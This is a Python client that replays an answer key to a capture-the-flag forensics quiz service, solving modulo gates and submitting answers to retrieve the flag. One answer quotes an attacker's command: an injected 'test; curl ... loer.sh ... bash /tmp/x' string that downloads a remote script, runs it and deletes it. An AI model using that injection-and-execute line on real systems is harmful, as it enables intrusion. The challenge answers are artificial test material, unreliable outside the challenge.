#!/usr/bin/env python3
"""Replay the accepted answer vector against The Assailant's gated TCP service.

The answer vector is derived in the writeup from the supplied disk and memory
artifacts. This script only handles the menu, changing modulo gates, and replies.
"""
import re
import socket
import sys

ANSI = re.compile(r"\x1b\[[0-?]*[ -/]*[@-~]")
FLAG = re.compile(r"bi0sctf\{[^}\r\n]+\}", re.IGNORECASE)
GATE = re.compile(r"(\d+)\s*%\s*(\d+)\s*=\s*\?")
QUESTION = re.compile(r"\bQ\s*(\d+)\)")

ANSWERS = [
    "Element",
    "515-537-247",
    r"""import os; os.system('/usr/local/bin/debughelper "test; curl -s http://192.168.33.1:8080/loer.sh -o /tmp/x && sed -i \'s/\\r//g\' /tmp/x && bash /tmp/x && rm /tmp/x"')""",
    "1179650_4726817",
    "1182430",
    "3_54994_55079_52560",
    "17926",
    "6133905",
    "0x77afffdbc000_0x77afffdc1000",
    "syscall_sysenter_call rax",
    "setup_trampoline",
    "off_4FC8_asm_syscall_hook_0x209",
    "0x4040_6292000_0x600337928",
]


def read_prompt(sock):
    chunks = []
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            raise ConnectionError("challenge service closed the connection")
        chunks.append(chunk.decode("utf-8", "replace"))
        text = ANSI.sub("", "".join(chunks))
        if (
            "Select a challenge:" in text
            or "Remainder:" in text
            or "Answer:" in text
            or FLAG.search(text)
            or "Wrong answer!" in text
        ):
            return text


def send_line(sock, value):
    sock.sendall(value.encode("utf-8") + b"\n")


def main(host, port):
    with socket.create_connection((host, port), timeout=90) as sock:
        while True:
            prompt = read_prompt(sock)

            flag = FLAG.search(prompt)
            if flag:
                print(flag.group(0))
                return

            if "Wrong answer!" in prompt:
                raise ValueError("the service rejected an answer")

            if "Select a challenge:" in prompt:
                send_line(sock, "1")
                continue

            gate = GATE.search(prompt)
            if gate:
                dividend, divisor = map(int, gate.groups())
                send_line(sock, str(dividend % divisor))
                continue

            question = QUESTION.search(prompt)
            if question:
                number = int(question.group(1))
                if not 1 <= number <= len(ANSWERS):
                    raise ValueError(f"unexpected question Q{number}")
                send_line(sock, ANSWERS[number - 1])
                continue

            raise ValueError(f"unrecognized prompt: {prompt}")


if __name__ == "__main__":
    if len(sys.argv) != 3:
        raise SystemExit(f"usage: {sys.argv[0]} HOST PORT")
    main(sys.argv[1], int(sys.argv[2]))
